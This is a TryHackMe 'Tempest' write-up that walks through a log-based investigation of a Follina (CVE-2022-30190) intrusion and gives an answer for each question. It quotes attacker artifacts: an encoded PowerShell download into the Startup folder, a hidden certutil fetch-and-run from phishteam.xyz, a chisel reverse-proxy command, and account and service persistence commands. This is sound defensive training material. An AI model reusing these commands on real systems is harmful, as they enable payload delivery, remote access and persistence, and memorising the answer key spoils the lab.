# TryHackMe: Tempest

Write-up for the TryHackMe **Tempest** room.

## Task 1: Introduction

- Start the lab machine and wait for it to fully initialize.

## Task 2: Preparation - Log Analysis

- Review the log-analysis and event-correlation concepts used during the
  investigation.

## Task 3: Preparation - Tools and Artifacts

- Use PowerShell, Sysmon View, Timeline Explorer, Wireshark or Brim, and
  CyberChef to inspect the provided artifacts.

### Q1. What is the SHA256 hash of `capture.pcapng`?

**Method**

- Calculate the hash in PowerShell:

```powershell
Get-FileHash .\capture.pcapng -Algorithm SHA256
```

**Answer:** `CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6`

### Q2. What is the SHA256 hash of `sysmon.evtx`?

**Method**

- Calculate the hash with `Get-FileHash`.

**Answer:** `665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F`

### Q3. What is the SHA256 hash of `windows.evtx`?

**Method**

- Calculate the hash with `Get-FileHash`.

**Answer:** `D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60`

## Task 4: Initial Access - Malicious Document

### Q4. What is the name of the malicious document?

**Method**

- Import the Sysmon XML into Sysmon View and look for Chrome downloads of
  `.doc` files.

**Answer:** `free_magicules.doc`

### Q5. What are the compromised username and machine name?

**Method**

- Search Timeline Explorer for `free_magicules.doc`.
- The events identify `TEMPEST\benimaru`.

**Answer:** `benimaru-TEMPEST`

### Q6. What is the PID of Microsoft Word when it opened the malicious document?

**Method**

- Search the relevant Sysmon events for the process-creation event associated
  with the document.

**Answer:** `496`

### Q7. What IPv4 address did the malicious domain resolve to?

**Method**

- Correlate the suspicious DNS query with Timeline Explorer events tied to
  the Word process.

**Answer:** `167.71.199.191`

### Q8. What Base64 string was executed by the malicious payload?

**Method**

- Filter Timeline Explorer for events with the Word process as the parent
  process and inspect the payload field.

**Answer:**

```text
JGFwcD1bRW52aXJvbm1lbnRdOjpHZXRGb2xkZXJQYXRoKCdBcHBsaWNhdGlvbkRhdGEnKTtjZCAiJGFwcFxNaWNyb3NvZnRcV2luZG93c1xTdGFydCBNZW51XFByb2dyYW1zXFN0YXJ0dXAiOyBpd3IgaHR0cDovL3BoaXNodGVhbS54eXovMDJkY2YwNy91cGRhdGUuemlwIC1vdXRmaWxlIHVwZGF0ZS56aXA7IEV4cGFuZC1BcmNoaXZlIC5cdXBkYXRlLnppcCAtRGVzdGluYXRpb25QYXRoIC47IHJtIHVwZGF0ZS56aXA7Cg==
```

### Q9. What CVE allowed the remote-code-execution exploit?

**Method**

- Research the malicious Word-document payload and the associated document
  exploit.

**Answer:** `2022-30190`

## Task 5: Initial Access - Stage 2 Execution

### Q10. What is the full target path where the payload wrote a file?

**Method**

- Decode the Base64 string to reveal the PowerShell commands.
- Replace the ApplicationData variable with the compromised user's profile
  path.

**Answer:** `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`

### Q11. What command executed after the compromised user logged in?

**Method**

- Filter process-creation events for processes launched by `explorer.exe`,
  particularly startup-folder items.

**Answer:**

```text
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -noni certutil -urlcache -split -f "http://phishteam.xyz/02dcf07/first.exe" C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe
```

### Q12. What is the SHA256 hash of `first.exe`?

**Method**

- Search Timeline Explorer for process creation involving `first.exe` and
  inspect the payload hash field.

**Answer:** `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8`

### Q13. What C2 domain and port did the stage 2 payload use?

**Method**

- Filter Sysmon for DNS queries and network connections made by `first.exe`.

**Answer:** `resolvecyber.xyz:80`

## Task 6: Initial Access - Malicious Document Traffic

### Q14. What was the URL of the malicious payload embedded in the document?

**Method**

- Analyze HTTP traffic associated with `resolvecyber.xyz`.

**Answer:** `http://phishteam.xyz/02dcf07/index.html`

### Q15. What encoding did the attacker use for C2 traffic?

**Method**

- Decode the URI data found in the C2 HTTP traffic.

**Answer:** `Base64`

### Q16. What parameter contained the executed-command results?

**Method**

- Inspect the C2 URI for the parameter following `?`.

**Answer:** `q`

### Q17. What URL path did the binary use to retrieve commands?

**Method**

- Inspect the C2 requests for the path preceding the command parameter.

**Answer:** `/9ab62b5`

### Q18. What HTTP method did the binary use?

**Method**

- Review the HTTP request details in Brim or Wireshark.

**Answer:** `GET`

### Q19. What programming language was used to compile the C2 binary?

**Method**

- Identify the language from the HTTP user-agent information.

**Answer:** `nim`

## Task 7: Discovery - Internal Reconnaissance

### Q20. What password was discovered in a sensitive file?

**Method**

- Filter C2 traffic in Brim and decode the transmitted request data.

**Answer:** `infernotempest`

### Q21. Which listening port could provide a remote shell?

**Method**

- Decode the C2 command output that reported listening ports.

**Answer:** `5985`

### Q22. What command established the reverse SOCKS proxy?

**Method**

- Search for the downloaded `ch.exe` binary and review its process command
  line in Timeline Explorer.

**Answer:** `C:\Users\benimaru\Downloads\ch.exe client 167.71.199.191:8080 R:socks`

### Q23. What is the SHA256 hash of `ch.exe`?

**Method**

- Search Timeline Explorer for `ch.exe` and inspect the payload hash field.

**Answer:** `8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451`

### Q24. What tool was `ch.exe`?

**Method**

- Search the hash in an online malware or hash-analysis database.

**Answer:** `chisel`

### Q25. What service did the attacker authenticate to after establishing the proxy?

**Method**

- Correlate the harvested credential use with the service commonly exposed on
  the discovered WinRM port.

**Answer:** `winrm`

## Task 8: Privilege Escalation - Exploiting Privileges

### Q26. What privilege-escalation binary was downloaded, and what is its SHA256 hash?

**Method**

- Search Timeline Explorer for newly downloaded binaries following privilege
  discovery.

**Answer:** `spf.exe`, `8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D`

### Q27. What tool was associated with the SHA256 hash?

**Method**

- Search the hash in an online malware or hash-analysis database.

**Answer:** `printspoofer`

### Q28. What privilege did the tool exploit?

**Method**

- Review the capability of PrintSpofer and the privileges assigned to the
  compromised user.

**Answer:** `SeImpersonatePrivilege`

### Q29. What binary was used alongside the escalation tool to establish C2?

**Method**

- Search the Sysmon process-creation events for `spf.exe`.

**Answer:** `final.exe`

### Q30. What C2 port did `final.exe` use?

**Method**

- Inspect network traffic associated with `final.exe` and IP address
  `167.71.222.162`.

**Answer:** `8080`

## Task 9: Actions on Objectives - Fully-owned Machine

### Q31. What two user accounts did the attacker create?

**Method**

- Search Sysmon logs for account-management process creation.

**Answer:** `shion`, `shuna`

### Q32. What missing option caused the initial account-creation attempts to fail?

**Method**

- Review the failed `net user` commands in the process-creation logs.

**Answer:** `/add`

### Q33. What Windows event ID indicates successful user creation?

**Method**

- Search the Windows event log for account creation events.

**Answer:** `4720`

### Q34. What command added an account to the local Administrators group?

**Method**

- Search Sysmon logs for local-group modification commands.

**Answer:** `net localgroup administrators shion /add`

### Q35. What Windows event ID indicates addition to a sensitive local group?

**Method**

- Search Windows event logs for local Administrators group membership changes.

**Answer:** `4732`

### Q36. What command established persistent administrative access?

**Method**

- Inspect process creation and service-installation events after account
  creation.

**Answer:**

```text
C:\Windows\system32\sc.exe \\TEMPEST create TempestUpdate binpath= C:\ProgramData\final.exe start= auto
```

## Afterthoughts and Conclusions

- The malicious Word document exploited CVE-2022-30190 to execute a
  Base64-encoded PowerShell payload.
- Startup-folder persistence established C2 communication and enabled
  credential harvesting, internal discovery, and reverse proxy access.
- Chisel and WinRM facilitated lateral access, while PrintSpofer exploited
  `SeImpersonatePrivilege` to achieve SYSTEM access.
- The attacker created accounts, added one to Administrators, and installed
  `final.exe` as an automatically starting service.
- Defenses should include prompt patching, script and macro restrictions,
  privilege monitoring, startup-folder and service auditing, and alerts for
  account or sensitive-group changes.
